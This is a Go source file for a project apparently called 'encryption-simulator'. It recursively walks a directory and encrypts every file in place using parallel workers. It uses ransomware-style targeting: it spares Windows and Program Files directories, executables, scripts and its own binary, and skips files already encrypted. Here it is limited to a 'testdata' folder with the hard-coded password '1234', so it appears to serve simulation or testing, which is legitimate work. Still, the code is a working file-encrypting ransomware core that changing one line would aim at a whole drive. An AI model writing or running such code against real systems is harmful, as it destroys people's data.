package main

import (
	"fmt"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"sync"

	"encryption-simulator/internal/crypto"
	"encryption-simulator/internal/file"
)

// 🔥 CPU 기반 worker 설정
var workerCount = runtime.NumCPU() * 2

// 🔥 실행파일 경로 (1번만 계산)
var exePath, _ = os.Executable()

// ✔ 대상 확장자
// var includeExt = map[string]bool{
// 	".txt":  true,
// 	".log":  true,
// 	".json": true,
// }

// ❌ 제외 확장자
var excludeExt = map[string]bool{
	".exe": true,
	".dll": true,
	".sys": true,
	".bat": true,
	".ps1": true,
	".msi": true,
	".enc": true,
}

func isTargetFile(path string) bool {

	lowerPath := strings.ToLower(path)

	// 🔥 OS 영역 제외
	if strings.Contains(lowerPath, `c:\windows`) ||
		strings.Contains(lowerPath, `c:\program files`) ||
		strings.Contains(lowerPath, `c:\program files (x86)`) {
		return false
	}

	// 🔥 자기 실행파일 제외
	if path == exePath {
		return false
	}

	ext := strings.ToLower(filepath.Ext(path))

	if excludeExt[ext] {
		return false
	}

	return true
}

func isEncrypted(data []byte) bool {
	return len(data) >= len(crypto.Magic) &&
		string(data[:len(crypto.Magic)]) == string(crypto.Magic)
}

func worker(wg *sync.WaitGroup, jobs <-chan string, password []byte) {
	defer wg.Done()

	for path := range jobs {

		data, err := file.ReadFile(path)
		if err != nil {
			fmt.Println("읽기 실패:", path)
			continue
		}

		if isEncrypted(data) {
			fmt.Println("SKIP(이미 암호화):", path)
			continue
		}

		result, err := crypto.EncryptData(data, password)
		if err != nil {
			fmt.Println("암호화 실패:", path)
			continue
		}

		err = file.WriteFile(path, result)
		if err != nil {
			fmt.Println("쓰기 실패:", path)
			continue
		}

		fmt.Println("완료:", path)
	}
}

func main() {

	root := "testdata"
	password := []byte("1234")

	jobs := make(chan string, 100)
	var wg sync.WaitGroup

	// 🔥 병렬 worker 생성
	for i := 0; i < workerCount; i++ {
		wg.Add(1)
		go worker(&wg, jobs, password)
	}

	// 🔥 파일 순회
	filepath.Walk(root, func(path string, info os.FileInfo, err error) error {

		if err != nil {
			return nil
		}

		if info.IsDir() {
			return nil
		}

		if !isTargetFile(path) {
			return nil
		}

		jobs <- path
		return nil
	})

	close(jobs)
	wg.Wait()

	fmt.Println("전체 암호화 완료")
}